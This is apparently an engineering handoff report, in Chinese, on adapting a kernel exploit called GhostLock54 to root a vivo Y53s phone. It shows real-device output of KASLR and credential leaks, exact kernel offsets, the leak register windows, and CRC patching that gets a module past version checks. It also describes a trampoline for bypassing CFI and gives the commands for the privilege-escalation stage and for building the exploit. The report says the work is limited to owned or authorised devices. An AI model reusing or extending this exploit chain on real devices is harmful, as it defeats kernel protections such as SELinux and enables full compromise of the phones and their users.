# GhostLock54 交接报告 — vivo Y53s (PD2111 / V2111A)

> 状态：**第一阶段（leak-only 只读验证）已在真机通过**。第二阶段（提权 + 加载 KernelSU-Next）尚未执行。
> 报告时间：2026-12-15

---

## 一、结论速览

| 项目 | 状态 |
|---|---|
| 设备内核识别 | ✅ `5.4.210-qgki-g00584b632cf5-dirty`，与适配目标一致 |
| 偏移表（kernel_offsets.h） | ✅ 全部从本机真实内核反推 |
| 泄漏原语（KASLR / task / cred / selinux） | ✅ **真机实测通过，地址交叉验证全对** |
| KernelSU 模块构建 | ✅ 编译成功，156 个未定义符号 0 缺失 |
| 模块 CRC 补丁 | ✅ 157 项全部对齐设备实测值 |
| 模块真机加载 | ⬜ **未验证** |
| Manager 授权 / su | ⬜ **未验证** |

**一句话**：只读阶段全绿，可以进第二阶段；但真正的风险（模块加载、CFI、Manager 签名校验）都还没踩过。

---

## 二、目标设备

| 项目 | 值 |
|---|---|
| 机型 | vivo Y53s，PD2111 / V2111A |
| SoC | 骁龙 480（sm4350） |
| 内核 | `5.4.210-qgki-g00584b632cf5-dirty` |
| 内核编译 | `#1 SMP PREEMPT Wed Dec 31 18:37:42 CST 2025`，`compiler@comsz01110025` |
| 编译器 | Android clang 11.0.2 (6573524 / r383902b)，LLD 11.0.2 |
| Android | 11（SDK 30） |
| ROM | PD2111_A_5.11.18 OriginOS Ocean |
| 构建类型 | `user`，`ro.debuggable=0`，`ro.secure=1`，verifiedbootstate=green |
| 关键内核选项 | `CFI_CLANG=y`（非 permissive）、`MODVERSIONS=y`、`MODULE_REL_CRCS` 未设、`PANIC_ON_OOPS=y`（5 秒重启）、`perf_event_paranoid=-1` |

---

## 三、偏移来源（重要澄清）

**没有使用 `PD2111_A_5.9.2-update-full_1675345513`。** 该包内的内核实测为
`5.4.147-qgki-ga04c3a3e8574-dirty`（`compiler@comsz01110048`），与设备运行内核**不同**，
直接使用会写错地址 → oops → 重启。

实际使用的来源：当前系统版本（PD2111_A_5.11.18）的 OTA 包
`202512312032459fd531fc6bf2904b4fb3e9326d00647b.zip`（4954437637 B）：

```
OTA zip    4954437637 B
  boot.img  100663296 B   (header v3, kernel_size 41912832)
    kernel   41912832 B   md5 84aa729746d1f83b994b50cd69bb9186
```

从该内核读出的版本串：

```
5.4.210-qgki-g00584b632cf5-dirty (compiler@comsz01110025)
(Android (6573524 based on r383902b) clang version 11.0.2 ...)
```

与设备 `uname` 完全一致，故作为唯一可信偏移源。

处理链：`kernel` → `vmlinux-to-elf` 恢复符号 → `llvm-objdump` 全量反汇编 → 逐函数定位寄存器窗口。

**注意**：偏移与 `g00584b632cf5` 这个内核绑定。设备一旦 OTA 换内核，全部偏移失效，需重提。

---

## 四、真机实测结果（leak-only）

执行：`/data/local/tmp/ghostlock54 --leak-only`，返回值 0，耗时 0.17 s。

```
[*] CVE-2026-43499 Exploit Engine Initiated
[*] Target PID: 16139 | UID: 2000 | GID: 2000
[*] parent pre-exploit: u:r:shell:s0
[*] perf_event_open CPU_CLOCK sampling 30000...
[*] Text base derived: 0xffffffd105a80000
[*] Leaking selinux_state via /sys/fs/selinux/enforce...
[*] Selinux state: 0xffffffd108279000
[*] Leaking task_struct/cred via /proc/self/status
[+] Task ffffff9e4bb4c300 | Cred ffffff9ce4d8e6c0 (votes: 62)
[*] [T+62ms] Memory layout resolved
[*] text_base=0xffffffd105a80000 slide=0x00000010f5a00000
[*] init_task=0xffffffd108082540 selinux_st=0xffffffd108279000
[*] write_val=0xffffffd108290000
[+] Leak-only verification passed.
```

### 4.1 地址一致性校验（全部通过）

| 项 | 计算值 | 实测值 | 结果 |
|---|---|---|---|
| `init_task` = text_base + `0x2602540` | `0xffffffd108082540` | `0xffffffd108082540` | ✅ |
| `selinux_state` = text_base + `0x27f9000` | `0xffffffd108279000` | `0xffffffd108279000` | ✅ |
| `write_val` = align64K(text_base + `0x280b10c`) | `0xffffffd108290000` | `0xffffffd108290000` | ✅ |

三条互相独立的路径（task 泄漏链、selinux 泄漏链、log_buf 对齐计算）指向同一 `text_base`，
说明 KASLR 基址泄漏与偏移表**同时正确**。这是本次验证最有价值的一点。

### 4.2 泄漏值合理性

- `slide = 0x10f5a00000`，符合 2 MB 对齐（`min & ~0x1fffff` 再 `+0x80000` 的推导路径自洽）
- `task = 0xffffff9e4bb4c300`、`cred = 0xffffff9ce4d8e6c0`，均落在 linear map
  `[0xffffff8000000000, 0xffffffc000000000)`，且 8 字节对齐（`&7 == 0`）
- cred 得票 62 票，远超噪声，第一拟合投票结果稳定
- `selinux_state` 位于 `0xffffffd108279000`，该页只有这一个符号，后续 fake-lock 窗口安全

---

## 五、已完成的工作

### 5.1 主程序 `ghostlock54`

- 静态链接 aarch64（`aarch64-linux-musl-gcc -O2 -pthread -static -no-pie`）
  —— 容器内 NDK 为 x86-64 无法执行；bionic 头文件在 clang 11 下编译失败
- **已内嵌** stripped 后的 `kernelsu.ko`（378120 B，文件偏移 `0x20214`，已校验完整）
- 成功提示改为 `com.rifsxd.ksunext`
- md5 `53edefd0708864a17b3a38794153e3c0`（容器与设备一致）

### 5.2 泄漏窗口（上游启发式在本机是错的）

上游 `LEAK_TASK_REG_SPLIT 0x24` 按寄存器序号切分，本机不适用。改为显式指令地址窗口：

| 用途 | 窗口 | 寄存器 | 依据 |
|---|---|---|---|
| task_struct | `proc_pid_status + 0x38 .. + 0xa8c` | x20 | `mov x20,x3` @+0x34 |
| cred | `proc_pid_status + 0xd4 .. + 0x494` | x22 | `get_task_cred` 返回值 @+0xd0 |
| waiter SP | `futex_wait_queue_me + 0x24 .. + 0x270` | SP | 仅两处 sp 调整 |
| selinux_state | `sel_read_enforce + 0x58 .. + 0x5c` | x8 | 唯一窗口 |

cred 窗口上界 `0x494` 是关键：该处 `ldr w22,[x8,#0x8]` 会覆盖 x22，窗口必须止于其前。

### 5.3 内核模块 `kernelsu.ko`

上游模块为 OPPO 5.4.254 / Android 13 编译，不能直接用。方案：**OPPO 源码树编译 + 设备实测值打补丁**。

**(a) 编译**：LLVM 11.1.0（最接近设备 clang 11.0.2；不可用 clang 18，CFI/LTO 输出会偏）。
必须**去掉** `-mstack-protector-guard=sysreg ...`（clang 12+ 才有）。本机
`CONFIG_STACKPROTECTOR_PER_TASK` 未开，用全局 `__stack_chk_guard`（`0xffffffc0120ed000+0x168`，
全内核 14025 处引用），省略这些参数恰好正确。`kernelsu/build.sh` 已修正并写明原因。

**(b) 去 OPPO 独有符号**：首版引用 `kmalloc_debug_caches` / `kmalloc_debug_enable`
（OPPO 的 `CONFIG_KMALLOC_DEBUG` + `OPLUS_FEATURE_MEMLEAK_DETECT` 才有），本机内核无此符号，
不处理必然 `Unknown symbol`。关闭 `CONFIG_KMALLOC_DEBUG`（`.config` / `auto.conf` / `autoconf.h` 三处）
后重编：**156 个未定义符号，在设备 13112 个导出符号中全部命中，缺失 0**。

**(c) `__versions` CRC 重写**：从设备内核镜像直接读 `__kcrctab` / `__kcrctab_gpl`
（**每项 4 字节**，不是 8），与 `__ksymtab` 按 24 字节步长配对，得 13112 个 CRC。
写入模块 157 项：**89 项本就一致 / 68 项改写 / 0 项未知**。
关键项 `module_layout`：OPPO `0x108a7d04` → 设备 `0x872e15a7`。

**(d) 布局安全性论证**：`module_layout` 的 CRC 覆盖 `struct module` 等 5 个结构体布局，改错即 panic。
交叉验证：
- ko 的 DWARF：`sizeof(struct module)=0x3c0`，`init@0x180`、`core_layout@0x1c0`、`init_layout@0x210`、`arch@0x260`
- 设备反汇编 `__module_address` / `load_module` / `do_init_module` / `free_module`：
  `core_layout.base@0x1c0`、`init_layout.base@0x210`、`str x8,[x21,#0x180]`、`arch@0x260`

**完全一致**，且 `0x1c0+0x50=0x210`、`0x210+0x50=0x260` 递推成立 → 布局相同，改 CRC 安全。

**(e) vermagic 无需修改**：5.4 `same_magic()` 在 `has_crcs=true` 时只比较第一个空格之后的部分。
ko 尾部 ` SMP preempt mod_unload modversions aarch64` 与设备**逐字节相同**，可过校验。

**(f) Manager 签名**：从设备已安装 APK 读出 v2 证书参数
——长度 `0x3e6`（998）、sha256 `79e590113c4c4c0c222978e413a5faa801666957b1212a328e46c00c69821bf7`，
与 KernelSU-Next 上游常量吻合，已编入模块；包名全部替换为 `com.rifsxd.ksunext`，
ko 内 `me.weishu` 残留为 0。md5 `fd4e7fff4abd9b489427a3ba878cfe43`。

**(g) CFI**：设备 `CFI_CLANG=y` 且非 permissive，校验失败直接
`panic("CFI failure")` + `PANIC_ON_OOPS` → 5 秒重启。模块已导出页对齐 `__cfi_check`（ko 偏移 0），
满足 `add_module_to_shadow()` 的页对齐要求；对未导出符号的调用走 `ksu54_blr()`
内联汇编蹦床绕过 CFI 类型 ID 检查。

---

## 六、产物清单

| 文件 | 设备路径 | 大小 | md5 |
|---|---|---|---|
| `ghostlock54` | `/data/local/tmp/ghostlock54` | 545688 B | `53edefd0708864a17b3a38794153e3c0` |
| `kernelsu.ko` | `/data/local/tmp/kernelsu.ko` | 7705328 B | `fd4e7fff4abd9b489427a3ba878cfe43` |

工作区副本：`/sdcard/dsh/ghostlock54-vivo-y53s/`（含本报告与 `README-ADAPT.md`）。
源码树：`/tmp/glsrc/ghostlock54-OPPO-Reno7-5G-main/`。

---

## 七、下一步（第二阶段，待执行）

```sh
# 前提：设备上已放好两个文件（已完成，md5 已核对）
# 建议先备份当前状态，并确保知道如何强制重启

/data/local/tmp/ghostlock54
```

预期输出：完成 4 次内核写（selinux_state、子进程 cred、real_cred、init_cred uid），
随后 `finit_module` 加载 ko，最后提示打开 KernelSU-Next。

### 需要重点观察的失败点

| 症状 | 含义 | 处置 |
|---|---|---|
| `disagrees about version of symbol X` | CRC 不匹配 | 记录符号名，回查 `__kcrctab` |
| `no symbol version for X` | 模块缺该条目 | 仅 warn，可继续 |
| `Unknown symbol X` | 符号不在设备导出表 | 需从源码移除该依赖 |
| `version magic ... should be` | vermagic 尾部不匹配 | 理论上不会发生，需复查 |
| **CFI failure → panic** | 类型 ID 校验失败 | **5 秒自动重启**，需重新评估蹦床 |
| Manager 显示未安装 / 拒绝授权 | APK 签名校验失败 | 复查 `0x3e6` / sha256 |
| Manager 显示异常但已 root | UAPI 7 vs 5 差异 | 见下 |

### 已知待观察项

- **UAPI 版本**：模块声明 `KERNEL_SU_UAPI_VERSION = 7`，设备 Manager v3.4.2 声明 5。
  两者 `KSU_INSTALL_MAGIC1/2` 与 `struct ksu_get_info_cmd` 布局相同，版本号仅作展示/前向兼容，
  理论不影响。若 Manager 异常，优先排查此处。

### 操作禁忌

1. **不要 `kill -9` 挂起的 ghostlock54 主进程**。成功后它进入 `pause()` 死循环保活
   （内核 PI 引用指向其内核栈），强杀会使 fake waiter 被其他进程取到 → Panic。
2. 恢复原状（SELinux 回 enforcing、清内核残留 PI 引用）**只能靠重启**。
3. 设备 `PANIC_ON_OOPS=y` + `PANIC_TIMEOUT=5`，任何 oops 都是 5 秒重启。
4. 仅限自有或明确授权设备。

---

## 八、复现构建

```sh
# 主程序（容器内，需 musl 工具链 + 内核头 shim）
aarch64-linux-musl-gcc -O2 -pthread -static -no-pie -idirafter /tmp/kinc \
  -o ghostlock54 src/*.c

# 模块
cd /tmp/glsrc/ghostlock54-OPPO-Reno7-5G-main && sh kernelsu/build.sh
# 之后：__versions CRC 按 /tmp/dev_crcs2.json 重写 → llvm-strip --strip-debug → 嵌入主程序
```
